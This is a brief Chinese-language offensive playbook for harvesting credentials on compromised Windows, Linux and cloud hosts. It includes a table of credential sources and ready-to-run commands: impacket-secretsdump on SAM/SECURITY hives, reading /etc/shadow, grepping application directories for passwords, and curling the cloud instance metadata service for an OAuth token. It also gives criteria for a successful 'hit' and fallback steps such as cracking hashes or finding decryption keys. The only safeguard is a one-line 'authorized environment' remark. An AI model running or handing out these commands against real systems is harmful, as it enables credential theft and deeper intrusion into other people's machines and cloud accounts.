## 决策表

| 来源 | 位置 | 前提 |
| --- | --- | --- |
| LSASS | 进程内存 | 管理员/调试权限 |
| SAM/SECURITY | 注册表 hive | SYSTEM |
| 浏览器 | profile 目录 | 用户上下文 |
| 云元数据 | 169.254/100.100 | 实例内/SRF |
| 配置文件 | 应用目录/.env | 读权限 |
| 票据 | 内存/文件 | 用户上下文 |

## 最小可执行串

```bash
# Windows（授权环境）
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
# Linux
cat /etc/shadow 2>/dev/null; grep -rIl 'password' /app 2>/dev/null | head
# 云
curl -sS -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?...'
```

## 判据

- `hit`：拿到可用凭证（登录成功/令牌有效）
- 只导出哈希但登录失败：`unverified`
- 记录：来源、格式、可用范围、是否需二次利用

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| LSASS 被保护 | 转注册表/配置/浏览器 |
| 哈希不可传递 | 破解或转票据 |
| 云凭据过期 | 刷新或换实例 |
| 全是加密配置 | 找解密密钥/环境变量 |
